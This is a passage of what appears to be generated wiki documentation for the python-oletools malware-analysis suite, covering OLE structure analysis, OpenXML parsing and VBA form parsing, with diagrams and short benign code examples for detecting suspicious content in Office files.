| Streams | Data containers holding actual content (text, embedded objects, etc.) |
| Storages | Containers for other streams and storages (like folders) |
| Mini Stream | Storage for small streams (typically less than 4KB) |

### Physical Storage Layout

The OLE file physically stores data in sectors of fixed size (usually 512 bytes). Larger streams are stored across multiple sectors linked through the FAT.

```mermaid
graph LR
    subgraph "Physical Storage Structure"
        Header["Header Sector"]
        DirSector["Directory Sector"]
        FATSector["FAT Sectors"]
        DataSectors["Data Sectors"]
        
        Header --> FATSector
        Header --> DirSector
        FATSector --> DataSectors
        DirSector --> |"References"| DataSectors
    end
```

Sources: [oletools/olebrowse.py:80-122]()

## Analyzing OLE Structure with oletools

Python-oletools provides several utilities for analyzing different aspects of OLE file structure:

```mermaid
flowchart TD
    subgraph "OLE File Structure Analysis Tools"
        oledir["oledir - Directory Entries\nDisplay storage/stream hierarchy"]
        olemap["olemap - Sector Map\nVisualizes sector allocation"]
        olemeta["olemeta - Metadata Extraction\nReads document properties"]
        oletimes["oletimes - Timestamp Analysis\nExtracts creation/modification times"]
        olebrowse["olebrowse - OLE Browser\nGUI for exploring OLE structure"]
    end
    
    OLEFile["OLE File"] --> oledir
    OLEFile --> olemap
    OLEFile --> olemeta
    OLEFile --> oletimes
    OLEFile --> olebrowse
    
    olemeta --> SummaryInfo["SummaryInformation\nDocument Properties"]
    oletimes --> TimeStamps["Creation & Modification Times\nFor All Streams/Storages"]
    oledir --> DirectoryTree["Directory Tree\nStream/Storage Hierarchy"]
    olemap --> SectorAllocation["Sector Allocation Map\nFragmentation Analysis"]
```

Sources: [oletools/olemeta.py:87-127](), [oletools/oletimes.py:86-106](), [oletools/olebrowse.py:80-122]()

### Directory Structure Analysis (oledir)

The `oledir` tool displays the directory structure of an OLE file, showing:
- All storages and streams in hierarchical order
- Size information
- Entry types (storage/stream)
- CLSID information for storages

### Metadata Extraction (olemeta)

The `olemeta` tool extracts standard properties from OLE files, found in two special streams:

```mermaid
graph TD
    subgraph "OLE Metadata Streams"
        SummaryInfo["SummaryInformation Stream"]
        DocSummaryInfo["DocumentSummaryInformation Stream"]
    end
    
    SummaryInfo --> |"Contains"| BasicProps["Basic Properties\n- Title\n- Subject\n- Author\n- Keywords\n- Comments\n- Template\n- Last Author\n- Revision Number\n- Creation Time\n- Modification Time"]
    
    DocSummaryInfo --> |"Contains"| ExtendedProps["Extended Properties\n- Category\n- Presentation Target\n- Manager\n- Company\n- Content Type\n- Content Status"]
```

The implementation in olemeta.py handles extraction of these properties from both streams:

```python
meta = ole.get_metadata()
```

Sources: [oletools/olemeta.py:87-127]()

### Timestamp Analysis (oletimes)

The `oletimes` tool extracts and displays creation and modification timestamps from all streams and storages in an OLE file:

```
Stream/Storage name     Modification Time      Creation Time
Root                    2021-03-15 14:23:45    2021-03-15 14:23:45
'WordDocument'          2021-03-15 14:23:45    2021-03-15 14:23:45
'ObjectPool'            2021-03-15 14:23:45    2021-03-15 14:23:45
'ObjectPool/Object1'    2021-03-15 14:23:45    2021-03-15 14:23:45
```

Sources: [oletools/oletimes.py:86-106]()

### OLE Browser (olebrowse)

The `olebrowse` tool provides a graphical interface for exploring OLE files. It allows:
- Viewing the hierarchical structure of storages and streams
- Viewing stream contents in hexadecimal format
- Extracting streams to separate files

```mermaid
sequenceDiagram
    participant User
    participant olebrowse as "olebrowse"
    participant olefile as "olefile library"
    participant ezhexviewer as "ezhexviewer"
    
    User->>olebrowse: Open OLE file
    olebrowse->>olefile: Open file
    olefile->>olebrowse: Return OLE structure
    olebrowse->>User: Display stream/storage list
    User->>olebrowse: Select stream
    olebrowse->>User: Show actions (Hex view, Save)
    User->>olebrowse: Select "Hex view"
    olebrowse->>olefile: Read stream data
    olefile->>olebrowse: Return stream data
    olebrowse->>ezhexviewer: Display data in hex
    ezhexviewer->>User: Show hex view of stream
```

Sources: [oletools/olebrowse.py:80-122](), [oletools/ezhexviewer.py:150-157]()

## Security Implications of OLE Structure

Understanding OLE structure is critical for security analysis due to several reasons:

1. **Hidden Objects**: Malware can hide in less visible parts of the OLE structure
2. **Object Fragmentation**: Malicious content can be fragmented across sectors to evade detection
3. **Suspicious Patterns**: Certain structural anomalies may indicate malicious documents

The `oleid` tool identifies security indicators related to OLE structure:

```mermaid
graph TD
    subgraph "OLE Structure Security Indicators"
        objpool["ObjectPool Detection"]
        flash["Flash Objects Detection"]
        encr["Encryption Detection"]
    end
    
    OLEFile --> oleid["oleid"]
    oleid --> objpool
    oleid --> flash
    oleid --> encr
    
    objpool --> |"High Risk"| MaliciousObjects["Potential Malicious\nEmbedded Objects"]
    flash --> |"Medium Risk"| FlashExploits["Potential Flash Exploits"]
    encr --> |"Low/Medium Risk"| HiddenContent["Hidden/Protected Content"]
```

Sources: [oletools/oleid.py:390-413](), [oletools/oleid.py:482-507](), [oletools/oleid.py:334-360]()

### Detecting ObjectPools

ObjectPools are special storage objects that may contain embedded OLE objects or files, often used in malicious documents:

```python
# Excerpt from oleid.py's check_object_pool function
if self.ole.exists('ObjectPool'):
    objpool.value = True
    objpool.risk = RISK.LOW
    # Risk level may increase based on content type
```

Sources: [oletools/oleid.py:390-413]()

### Flash Objects Detection

Flash objects embedded in OLE files pose security risks due to numerous vulnerabilities:

```python
# Excerpt from oleid.py's check_flash function
for stream in self.ole.listdir():
    data = self.ole.openstream(stream).read()
    found = detect_flash(data)
    flash.value += len(found)
if flash.value > 0:
    flash.risk = RISK.MEDIUM
```

Sources: [oletools/oleid.py:482-507](), [oletools/pyxswf.py:135-153]()

## SWF Analysis in OLE Files

Python-oletools includes specialized functionality for detecting Flash (SWF) objects embedded in OLE files:

```mermaid
flowchart TD
    subgraph "SWF Detection Process"
        detect["detect_flash() Function"]
        pyxswf["pyxswf Tool"]
        xxxswf["xxxswf Module"]
    end
    
    OLEFile --> oleid
    oleid --> detect
    detect --> |"Found SWF"| Report["Report Flash Objects"]
    
    OLEFile --> pyxswf
    pyxswf --> xxxswf
    xxxswf --> |"Extract/Analyze"| SWFOutput["Extracted SWF Files"]
```

The `pyxswf` tool extends this capability to extract and analyze Flash objects from:
- OLE streams
- RTF embedded objects

Sources: [oletools/oleid.py:135-183](), [oletools/pyxswf.py:122-149]()

## Integration with Other Analysis Components

OLE structure analysis is often the first step in a comprehensive document analysis workflow:

```mermaid
flowchart LR
    subgraph "Analysis Pipeline"
        structureAnalysis["OLE Structure Analysis"]
        macroAnalysis["VBA Macro Analysis"]
        objectAnalysis["Embedded Object Analysis"]
        metadataAnalysis["Metadata Analysis"]
    end
    
    OLEFile --> structureAnalysis
    structureAnalysis --> |"Identifies streams\ncontaining macros"| macroAnalysis
    structureAnalysis --> |"Identifies streams\ncontaining objects"| objectAnalysis
    structureAnalysis --> |"Identifies property\nstreams"| metadataAnalysis
    
    macroAnalysis --> SecurityIndicators["Security Indicators"]
    objectAnalysis --> SecurityIndicators
    metadataAnalysis --> SecurityIndicators
```

For example, once an ObjectPool is identified through structure analysis, tools like `oleobj` can be used to extract and analyze the embedded objects.

Sources: [oletools/oleid.py:295-305]()

## VBA Forms Storage Analysis

OLE files can contain VBA forms, which are stored in special OLE streams. The `oleform.py` module provides functionality to parse these structures:

```mermaid
graph TD
    subgraph "VBA Forms Analysis"
        fstream["Forms Stream (/f)"]
        ostream["Object Stream (/o)"]
        FormControl["FormControl Parser"]
        VariousControls["Various Control Parsers\n- MorphDataControl\n- ImageControl\n- CommandButtonControl\n- etc."]
    end
    
    OLEFile --> fstream
    OLEFile --> ostream
    fstream --> FormControl
    FormControl --> |"Returns form variables"| Variables["Form Variables"]
    ostream --> VariousControls
    VariousControls --> |"Parses control properties"| Properties["Control Properties\n- Values\n- Captions\n- etc."]
```

The complex parsing of these streams is handled by the `extract_OleFormVariables` function:

```python
def extract_OleFormVariables(ole_file, stream_dir):
    control = ExtendedStream.open(ole_file, '/'.join(stream_dir + ['f']))
    variables = list(consume_FormControl(control))
    data = ExtendedStream.open(ole_file, '/'.join(stream_dir + ['o']))
    # ...process controls based on their type...
    return variables
```

Sources: [oletools/oleform.py:527-557]()

## Summary

OLE file structure analysis is a crucial component of the python-oletools suite, providing the foundation for more specialized analyses such as macro extraction and embedded object detection. The tools described in this page allow for comprehensive examination of OLE files, from basic structure visualization to detailed metadata extraction and security assessment.

When analyzing potentially malicious documents, starting with structure analysis helps identify suspicious patterns and locate areas of interest for deeper investigation. Used in conjunction with other oletools components, these structure analysis tools form a powerful toolkit for document forensics and security research.

---

# Page: OpenXML Support

# OpenXML Support

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/common/io_encoding.py](oletools/common/io_encoding.py)
- [oletools/mraptor_milter.py](oletools/mraptor_milter.py)
- [oletools/ooxml.py](oletools/ooxml.py)
- [oletools/ppt_parser.py](oletools/ppt_parser.py)
- [oletools/ppt_record_parser.py](oletools/ppt_record_parser.py)
- [oletools/record_base.py](oletools/record_base.py)
- [oletools/xls_parser.py](oletools/xls_parser.py)
- [tests/ooxml/__init__.py](tests/ooxml/__init__.py)
- [tests/ooxml/test_basic.py](tests/ooxml/test_basic.py)
- [tests/ooxml/test_zip_sub_file.py](tests/ooxml/test_zip_sub_file.py)
- [tests/test-data/ooxml/dde-in-excel2003.xml](tests/test-data/ooxml/dde-in-excel2003.xml)
- [tests/test-data/ooxml/harmless-clean-2003.xml](tests/test-data/ooxml/harmless-clean-2003.xml)
- [tests/test-data/ooxml/harmless-clean.xml](tests/test-data/ooxml/harmless-clean.xml)
- [tests/test-data/other/presentation.xps](tests/test-data/other/presentation.xps)

</details>



This page documents the OpenXML parsing capabilities in oletools, explaining how the library handles modern Microsoft Office file formats (.docx, .xlsx, .pptx) which are based on the Open XML standard. For information about traditional OLE file formats (.doc, .xls, .ppt), see [OLE File Structure Analysis](#3.1).

## Introduction to OpenXML

OpenXML files are essentially ZIP archives containing XML files and other resources. The oletools package includes dedicated functionality for:

1. Detecting OpenXML file types
2. Extracting content from the ZIP container
3. Parsing the XML structure
4. Providing access to both XML and non-XML parts

This functionality enables other tools in the oletools suite (like olevba, msodde, and mraptor) to analyze modern Office documents for malicious content.

Sources: [oletools/ooxml.py:3-14]()

## File Structure and Format Detection

### OpenXML File Structure

```mermaid
graph TD
    root["OpenXML File (.docx/.xlsx/.pptx)"] -->|"ZIP Container"| ct["[Content_Types].xml"]
    root --> |"ZIP Container"| rels["_rels/.rels"]
    root --> |"ZIP Container"| content["Document Content"]
    root --> |"ZIP Container"| meta["Metadata"]
    root --> |"ZIP Container"| other["Other Resources"]
    
    content --> word["word/document.xml (DOCX)"]
    content --> excel["xl/workbook.xml (XLSX)"]
    content --> ppt["ppt/presentation.xml (PPTX)"]
    
    meta --> core["docProps/core.xml"]
    meta --> app["docProps/app.xml"]
    
    other --> media["Media Files"]
    other --> themes["Themes"]
```

Sources: [oletools/ooxml.py:81-87](), [tests/ooxml/test_basic.py:24-76]()

### Format Detection

The ooxml module provides functions to detect and identify OpenXML files:

- `is_ooxml(filename)`: Determines if a file is an OpenXML file
- `get_type(filename)`: Identifies the specific type of document

Document types are defined as constants:

```
DOCTYPE_WORD = 'word'            # .docx files 
DOCTYPE_EXCEL = 'excel'          # .xlsx files
DOCTYPE_POWERPOINT = 'powerpoint' # .pptx files
DOCTYPE_WORD_XML = 'word-xml'    # Word 2003 XML
DOCTYPE_EXCEL_XML = 'excel-xml'  # Excel 2003 XML
```

The format detection checks for specific content types and XML namespaces to determine the document type.

Sources: [oletools/ooxml.py:111-123](), [oletools/ooxml.py:172-217]()

## Core Components

### Format Detection Workflow

```mermaid
flowchart TD
    start["File Input"] --> isZip{"Is ZIP file?"}
    isZip -->|"Yes"| checkContentType["Check [Content_Types].xml"]
    isZip -->|"No"| checkProgId["Check for XML prolog\nwith prog_id"]
    
    checkContentType --> hasWordTypes{"Contains Word\nContent Types?"}
    checkContentType --> hasExcelTypes{"Contains Excel\nContent Types?"}
    checkContentType --> hasPptTypes{"Contains PowerPoint\nContent Types?"}
    
    hasWordTypes -->|"Yes"| docWord["DOCTYPE_WORD"]
    hasExcelTypes -->|"Yes"| docExcel["DOCTYPE_EXCEL"]
    hasPptTypes -->|"Yes"| docPpt["DOCTYPE_POWERPOINT"]
    
    checkProgId --> isWordXml{"Word.Document?"}
    checkProgId --> isExcelXml{"Excel.Sheet?"}
    
    isWordXml -->|"Yes"| docWordXml["DOCTYPE_WORD_XML"]
    isExcelXml -->|"Yes"| docExcelXml["DOCTYPE_EXCEL_XML"]
    
    docWord --> result["Return Document Type"]
    docExcel --> result
    docPpt --> result
    docWordXml --> result
    docExcelXml --> result
```

Sources: [oletools/ooxml.py:172-217](), [oletools/ooxml.py:452-471]()

### Key Classes

The module includes three main classes:

1. **XmlParser**: Handles the parsing of XML content from OpenXML files
2. **ZipSubFile**: Provides file-like access to files within the ZIP container
3. **BadOOXML**: Exception raised for invalid OpenXML files

```mermaid
classDiagram
    class XmlParser {
        +filename
        +did_iter_all
        +subfiles_no_xml
        +is_single_xml()
        +iter_files(args)
        +iter_xml(subfiles, need_children, tags)
        +get_content_types()
        +iter_non_xml()
    }
    
    class ZipSubFile {
        +container
        +name
        +size
        +mode
        +handle
        +pos
        +open()
        +read(size)
        +seek(pos, offset)
        +reset()
        +close()
    }
    
    class BadOOXML {
        +filename
        +more_info
    }
    
    XmlParser ..> ZipSubFile : uses
    XmlParser ..> BadOOXML : throws
```

Sources: [oletools/ooxml.py:419-429](), [oletools/ooxml.py:238-416](), [oletools/ooxml.py:436-692]()

## XML Parsing Capabilities

The `XmlParser` class provides several key methods for working with OpenXML content:

### File Type Detection

- `is_single_xml()`: Determines if the file is a "single XML" file (like Office 2003 XML) or a ZIP-based OpenXML file

### Content Extraction

- `iter_files(args)`: Iterates through files in the ZIP container
- `iter_xml(subfiles, need_children, tags)`: Iterates through XML elements in specified subfiles
- `get_content_types()`: Retrieves content type information from the [Content_Types].xml file
- `iter_non_xml()`: Iterates through non-XML files in the container

### Sample XML Parsing Workflow

```mermaid
sequenceDiagram
    participant Client
    participant Parser as XmlParser
    participant ZIP as ZipFile
    participant XML as ElementTree
    
    Client->>Parser: new XmlParser(filename)
    Client->>Parser: iter_xml()
    
    Parser->>Parser: is_single_xml()
    
    alt is ZIP container
        Parser->>ZIP: open file
        ZIP-->>Parser: file handle
        loop for each subfile
            Parser->>ZIP: extract subfile
            ZIP-->>Parser: subfile data
            Parser->>XML: iterparse(subfile)
            XML-->>Parser: XML elements
            Parser-->>Client: yield (subfile, element, depth)
        end
    else is single XML
        Parser->>XML: iterparse(file)
        XML-->>Parser: XML elements
        Parser-->>Client: yield (None, element, depth)
    end
```

Sources: [oletools/ooxml.py:436-612](), [tests/ooxml/test_basic.py:77-151]()

## ZipSubFile Class

The `ZipSubFile` class is a crucial component that provides a file-like interface to files within the ZIP container, making it compatible with libraries that expect file objects. Key features include:

- File-like interface with `read()`, `seek()`, and `tell()` methods
- Context manager support (`with` statement)
- Ability to seek backward in the stream, despite limitations of ZipFile streams
- Size tracking and position management

Sources: [oletools/ooxml.py:238-416](), [tests/ooxml/test_zip_sub_file.py:1-167]()

## Integration with Other Tools

The OpenXML parsing functionality is used by several other tools in the oletools suite:

```mermaid
flowchart TB
    ooxml["ooxml.py"] --> olevba["olevba.py"]
    ooxml --> msodde["msodde.py"]
    ooxml --> mraptor["mraptor.py"]
    
    subgraph "File Type Support"
        docx["DOCX Files"]
        xlsx["XLSX Files"]
        pptx["PPTX Files"]
        xml["Office XML Files"]
    end
    
    docx --> ooxml
    xlsx --> ooxml
    pptx --> ooxml
    xml --> ooxml
    
    olevba --> maliciousMacros["Malicious Macro Detection"]
    msodde --> ddeLinks["DDE Link Detection"]
    mraptor --> automatedAnalysis["Automated Analysis"]
```

### Integration Examples:

1. **olevba**: Uses ooxml to extract VBA macros from modern Office files
2. **msodde**: Uses ooxml to detect Dynamic Data Exchange (DDE) links in Office files
3. **mraptor**: Uses ooxml for scanning macros in modern Office formats
4. **mraptor_milter**: Email filter using ooxml support for analyzing attachments

Sources: [oletools/mraptor_milter.py:305-322]()

## Content Type Handling

The module includes predefined content type identifiers for differentiating between Word, Excel, and PowerPoint documents:

```python
CONTENT_TYPES_EXCEL = (
    'application/vnd.openxmlformats-officedocument.spreadsheetml.',
    'application/vnd.ms-excel.',
)
CONTENT_TYPES_WORD = (
    'application/vnd.openxmlformats-officedocument.wordprocessingml.',
)
CONTENT_TYPES_PPT = (
    'application/vnd.openxmlformats-officedocument.presentationml.',
)
```

These identifiers are used to determine the document type from the contents of the [Content_Types].xml file.

Sources: [oletools/ooxml.py:86-104](), [oletools/ooxml.py:623-651]()

## Handling Special Cases

### Office 2003 XML Format

The module can detect and parse Office 2003 XML documents, which are single XML files rather than ZIP containers:

```python
OFFICE_XML_PROGID_REGEX = r'<\?mso-application progid="(.*)"\?>'
WORD_XML_PROG_ID = 'Word.Document'
EXCEL_XML_PROG_ID = 'Excel.Sheet'
```

The detection checks for the presence of these identifiers in the XML prolog.

Sources: [oletools/ooxml.py:107-110](), [oletools/ooxml.py:452-471](), [tests/test-data/ooxml/harmless-clean.xml:1-3]()

### Handling Non-XML Parts

For files within the ZIP container that are not XML (e.g., embedded objects, media files), the module provides the `iter_non_xml()` method to extract and analyze them:

```python
def iter_non_xml(self):
    """ retrieve subfiles that were found by iter_xml to be non-xml
    
    also looks for content type info in the [Content_Types].xml subfile.
    
    yields 3-tuples (filename, content_type, file_handle)
    """
```

This allows other tools to access and analyze these parts for potential security threats.

Sources: [oletools/ooxml.py:653-691]()

## Unicode Handling

The module includes functions for handling Unicode in XML files, ensuring proper text extraction regardless of encoding:

- `read_unicode()`: Reads Unicode strings from XLUnicodeStringNoCch structures
- `read_unicode_2byte()`: Handles two-byte Unicode characters

Additional utilities in the `io_encoding` module help ensure correct handling of Unicode across different environments.

Sources: [oletools/common/io_encoding.py:85-97](), [oletools/common/io_encoding.py:149-197]()

## Usage Examples

### Basic Format Detection

```python
from oletools import ooxml

# Check if a file is an OpenXML file
if ooxml.is_ooxml('document.docx'):
    # Get the document type
    doctype = ooxml.get_type('document.docx')
    if doctype == ooxml.DOCTYPE_WORD:
        print("This is a Word document")
    elif doctype == ooxml.DOCTYPE_EXCEL:
        print("This is an Excel document")
    elif doctype == ooxml.DOCTYPE_POWERPOINT:
        print("This is a PowerPoint document")
```

### Parsing XML Content

```python
from oletools import ooxml

# Create a parser for an OpenXML file
parser = ooxml.XmlParser('document.docx')

# Iterate through all XML elements in the file
for subfile, elem, depth in parser.iter_xml():
    # Process each XML element
    print(f"{subfile} - {ooxml.debug_str(elem)}")

# Iterate through specific subfiles only
subfiles = ['word/document.xml', 'docProps/core.xml']
for subfile, elem, depth in parser.iter_xml(subfiles):
    # Process elements from specific subfiles
    pass

# Iterate through specific XML tags only
for subfile, elem, depth in parser.iter_xml(tags='{http://schemas.openxmlformats.org/wordprocessingml/2006/main}p'):
    # Process only paragraph elements
    pass
```

### Accessing Non-XML Content

```python
from oletools import ooxml

parser = ooxml.XmlParser('presentation.pptx')
# First iterate through all XML to identify non-XML parts
for subfile, elem, depth in parser.iter_xml():
    pass  # This builds the list of non-XML files internally

# Now we can access non-XML parts
for subfile, content_type, handle in parser.iter_non_xml():
    # Process binary content
    data = handle.read()
    print(f"Found non-XML file: {subfile}, type: {content_type}, size: {len(data)}")
```

Sources: [oletools/ooxml.py:694-725](), [tests/ooxml/test_basic.py:113-150]()

## Summary

The OpenXML support in oletools provides a comprehensive framework for parsing, analyzing, and extracting content from modern Office file formats. It enables other tools in the suite to detect malicious content such as macros, DDE links, and embedded objects across both legacy and modern Office documents.

The modular design separates file type detection, XML parsing, and ZIP container handling, creating a flexible system that can be extended for various analysis needs.

---

# Page: VBA Forms and Advanced Parsing

# VBA Forms and Advanced Parsing

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/oleform.py](oletools/oleform.py)
- [oletools/thirdparty/oledump/__init__.py](oletools/thirdparty/oledump/__init__.py)
- [oletools/thirdparty/oledump/oledump_extract.py](oletools/thirdparty/oledump/oledump_extract.py)
- [oletools/thirdparty/oledump/plugin_biff.py](oletools/thirdparty/oledump/plugin_biff.py)
- [oletools/thirdparty/xxxswf/xxxswf.py](oletools/thirdparty/xxxswf/xxxswf.py)

</details>



## Purpose and Scope

This document covers how oletools parses and extracts information from Visual Basic for Applications (VBA) forms embedded in Microsoft Office documents. VBA forms are interactive user interface elements that can contain controls such as text boxes, buttons, and labels. From a security perspective, these forms are significant as they may contain hidden values, embedded macros, or malicious code that traditional macro analysis might miss.

For information about general VBA macro analysis, see [olevba - VBA Macro Analysis](#2.1). For details about OLE file structure analysis, see [OLE File Structure Analysis](#3.1).

## VBA Forms Structure Overview

VBA forms are stored within the OLE container of Office documents according to the MS-OFORMS specification. The forms and their controls are organized in a hierarchical structure with various properties and attributes.

```mermaid
graph TD
    subgraph "VBA Form Storage"
        OLEDoc["OLE Document"]
        FormStorage["Forms Storage"]
        FormStream["Form Stream ('f')"]
        DataStream["Data Stream ('o')"]
        
        OLEDoc --> FormStorage
        FormStorage --> FormStream
        FormStorage --> DataStream
    end
    
    subgraph "Form Structure"
        FormControl["FormControl"]
        SiteControl["OleSiteConcreteControl"]
        Controls["Form Controls"]
        
        FormControl --> SiteControl
        SiteControl --> Controls
        
        Controls --> TextBox["Text Box\n(MorphDataControl)"]
        Controls --> Button["Button\n(CommandButtonControl)"]
        Controls --> Label["Label\n(LabelControl)"] 
        Controls --> Image["Image\n(ImageControl)"]
        Controls --> Other["Other Controls"]
    end
```

Sources: [oletools/oleform.py:1-50](), [oletools/oleform.py:527-557]()

## Key Components of the oleform Module

The `oleform.py` module consists of several key components that work together to parse VBA forms:

### Mask Classes

Mask classes define structures for different VBA form elements, determining which properties are present and how to interpret the binary data.

```mermaid
classDiagram
    Mask <|-- FormPropMask
    Mask <|-- SitePropMask
    Mask <|-- MorphDataPropMask
    Mask <|-- ImagePropMask
    Mask <|-- CommandButtonPropMask
    Mask <|-- SpinButtonPropMask
    Mask <|-- TabStripPropMask
    Mask <|-- LabelPropMask
    Mask <|-- ScrollBarPropMask

    class Mask {
        +_val: list
        +_size: int
        +_names: list
        +__str__()
        +__getattr__(name)
        +consume(stream, props)
    }

    class FormPropMask {
        +_size = 28
        +_names = ["Unused1", "fBackColor", "..."] 
    }

    class MorphDataPropMask {
        +_size = 33
        +_names = ["fVariousPropertyBits", "..."] 
    }

    class SitePropMask {
        +_size = 15
        +_names = ["fName", "fTag", "..."] 
    }
```

Sources: [oletools/oleform.py:51-145]()

### ExtendedStream Class

The `ExtendedStream` class handles binary stream operations with advanced capabilities for navigating complex binary structures:

```mermaid
classDiagram
    class ExtendedStream {
        +_pos: int
        +_jumps: list
        +_stream: stream
        +_path: string
        +_padding: boolean
        +_pad_start: int
        +open(ole_file, path)
        +read(size)
        +will_jump_to(size)
        +will_pad()
        +padded_struct()
        +__enter__()
        +__exit__()
        +unpacks(format, size)
        +unpack(format, size)
        +check_values(name, format, size, expected)
    }
```

Sources: [oletools/oleform.py:146-226]()

### Consumer Functions

The module contains specialized consumer functions for parsing different types of VBA form controls:

| Function | Purpose | File Reference |
|----------|---------|----------------|
| `consume_TextProps` | Handles text properties | [oletools/oleform.py:228-233]() |
| `consume_GuidAndFont` | Processes font information | [oletools/oleform.py:234-249]() |
| `consume_GuidAndPicture` | Handles embedded pictures | [oletools/oleform.py:251-259]() |
| `consume_FormControl` | Processes form container | [oletools/oleform.py:331-364]() |
| `consume_MorphDataControl` | Handles text boxes and similar controls | [oletools/oleform.py:366-419]() |
| `consume_ImageControl` | Processes image controls | [oletools/oleform.py:421-432]() |
| `consume_CommandButtonControl` | Handles button controls | [oletools/oleform.py:434-446]() |
| `consume_LabelControl` | Processes label controls | [oletools/oleform.py:486-514]() |

Sources: [oletools/oleform.py:228-526]()

## VBA Form Parsing Process

The parsing process involves several steps to extract information from VBA forms:

```mermaid
flowchart TD
    start["Start Form Analysis"]
    findStream["Locate Form Streams in OLE Document"]
    extractVars["Call extract_OleFormVariables"]
    openF["Open Form Control Stream ('f')"]
    parseForm["Parse Form Structure with consume_FormControl"]
    openO["Open Object Stream ('o')"]
    parseControls["Parse Each Control Based on ClsidCacheIndex"]
    determineType["Determine Control Type by ClsidCacheIndex"]
    parseSpecific["Call Specific Consumer Function for Control Type"]
    extractData["Extract Values, Caption, and Other Properties"]
    returnVars["Return List of Extracted Variables"]
    
    start --> findStream
    findStream --> extractVars
    extractVars --> openF
    openF --> parseForm
    parseForm --> openO
    openO --> parseControls
    parseControls --> determineType
    determineType --> parseSpecific
    parseSpecific --> extractData
    extractData --> returnVars
```

Sources: [oletools/oleform.py:527-557]()

## Control Type Handling

The `extract_OleFormVariables` function identifies different control types based on the `ClsidCacheIndex` value and calls the appropriate consumer function:

```mermaid
graph TD
    ClsidCache["ClsidCacheIndex Value"] --> Branching
    
    subgraph "Branching"
        Check7["Index = 7 ?"] -->|Yes| FormControl["consume_FormControl"]
        Check7 -->|No| Check12["Index = 12 ?"]
        
        Check12 -->|Yes| ImageControl["consume_ImageControl"]
        Check12 -->|No| Check15["Index = 15, 23-28 ?"]
        
        Check15 -->|Yes| MorphData["consume_MorphDataControl\n(TextBox-like controls)"]
        Check15 -->|No| Check16["Index = 16 ?"]
        
        Check16 -->|Yes| SpinButton["consume_SpinButtonControl"]
        Check16 -->|No| Check17["Index = 17 ?"]
        
        Check17 -->|Yes| CommandButton["consume_CommandButtonControl"]
        Check17 -->|No| Check21["Index = 21 ?"]
        
        Check21 -->|Yes| Label["consume_LabelControl"]
        Check21 -->|No| OtherChecks["Other Checks..."]
    end
    
    FormControl --> ReturnVars["Return Variables"]
    ImageControl --> ReturnVars
    MorphData --> ReturnVars
    SpinButton --> ReturnVars
    CommandButton --> ReturnVars
    Label --> ReturnVars
    OtherChecks --> ReturnVars
```

Sources: [oletools/oleform.py:532-556]()

## Control Properties and Values

Different VBA form controls store different types of properties. Here's a summary of key properties extracted from common controls:

| Control Type | ClsidCacheIndex | Key Properties | Extraction Function |
|--------------|-----------------|----------------|---------------------|
| Text Box and similar controls | 15, 23-28 | value, caption, group_name | consume_MorphDataControl |
| Label | 21 | caption | consume_LabelControl |
| Command Button | 17 | caption, accelerator | consume_CommandButtonControl |
| Image | 12 | picture, mouseIcon | consume_ImageControl |
| Spin Button | 16 | min, max, position | consume_SpinButtonControl |
| Tab Strip | 18 | tabs, tabData | consume_TabStripControl |
| Scroll Bar | 47 | min, max, position | consume_ScrollBarControl |

Sources: [oletools/oleform.py:366-419](), [oletools/oleform.py:434-446](), [oletools/oleform.py:486-514]()

## Advanced Parsing Techniques

### Binary Structure Parsing

The oleform module uses several advanced techniques to handle complex binary structures:

1. **Padding and Alignment**: The `padded_struct` method in `ExtendedStream` handles data alignment.
2. **Context Managers**: The `will_jump_to` and `will_pad` methods with Python's context managers (`with` statement) enable efficient navigation of nested structures.
3. **Structure Validation**: Functions like `check_values` validate expected values to ensure proper parsing.

```python
# Example of context manager usage for parsing nested structures
with stream.will_jump_to(cbMorphData):
    propmask = MorphDataPropMask(stream.unpack('<Q', 8))
    with stream.padded_struct():
        # Parse specific properties based on property mask...
```

Sources: [oletools/oleform.py:146-226](), [oletools/oleform.py:366-419]()

### Compressed Data Handling

The module can handle different types of string encodings and compression:

| Function | Purpose |
|----------|---------|
| `consume_CountOfBytesWithCompressionFlag` | Extracts count of bytes or characters with compression flags |

Sources: [oletools/oleform.py:261-264]()

## Security Implications

VBA forms can contain several elements of security interest:

1. **Hidden Values**: Form controls may contain hidden values not visible in the document UI
2. **Control Names and Tags**: These can contain obfuscated code or scripts
3. **Embedded Objects**: Images and other objects can contain malicious content
4. **Event Handlers**: Forms often have event handlers that execute VBA code
5. **Combined Threats**: Form elements may be used alongside traditional VBA macros for complex attacks

## Integration with oletools

The VBA form parsing functionality integrates with other oletools components:

```mermaid
graph TD
    subgraph "oletools Ecosystem"
        olevba["olevba\nVBA Macro Analysis"]
        oleid["oleid\nSecurity Indicators"]
        oleform["oleform\nVBA Form Analysis"]
        mraptor["mraptor\nMalicious Macro Detection"]
        
        olevba -->|"uses"| oleform
        oleid -->|"can use"| oleform
        oleform -->|"feeds data to"| mraptor
    end
    
    subgraph "Related Components"
        BIFF["BIFF Parser\n(Excel Binary Format)"]
        SWF["SWF Analysis\n(Flash Content)"]
        
        oleform -.->|"complemented by"| BIFF
        oleform -.->|"may use"| SWF
    end
```

Sources: [oletools/oleform.py:1-13]()

## Usage Example

To extract variables from VBA forms in an OLE file:

```python
import olefile
from oletools.oleform import extract_OleFormVariables

# Open the OLE file
ole = olefile.OleFile('sample.doc')

# Identify form storage paths (typically in "Macros/UserForm1")
form_path = ['Macros', 'UserForm1']

# Extract variables from the form
variables = extract_OleFormVariables(ole, form_path)

# Process the extracted variables
for var in variables:
    if var['name']:
        print(f"Name: {var['name']}")
    if var['caption']:
        print(f"Caption: {var['caption']}")
    if var['value']:
        print(f"Value: {var['value']}")
```

Sources: [oletools/oleform.py:527-557]()

## MS-OFORMS Specification References

The implementation is based on the MS-OFORMS specification, which defines the binary format for VBA forms. Some key sections referenced in the code:

| Section | Description | File Reference |
|---------|-------------|----------------|
| 2.2.10.2 | FormPropMask structure | [oletools/oleform.py:72-80]() |
| 2.2.10.12.2 | SitePropMask structure | [oletools/oleform.py:82-87]() |
| 2.2.5.2 | MorphDataPropMask structure | [oletools/oleform.py:89-98]() |
| 2.2.10.12.1 | OleSiteConcreteControl structure | [oletools/oleform.py:282-329]() |
| 2.2.5.1 | MorphDataControl structure | [oletools/oleform.py:366-419]() |

Sources: [oletools/oleform.py:41]()

## Limitations and Future Development

The current implementation has some limitations:

1. Not all control types are fully supported (noted by the error message in line 555)
2. Some complex structures might not be completely parsed
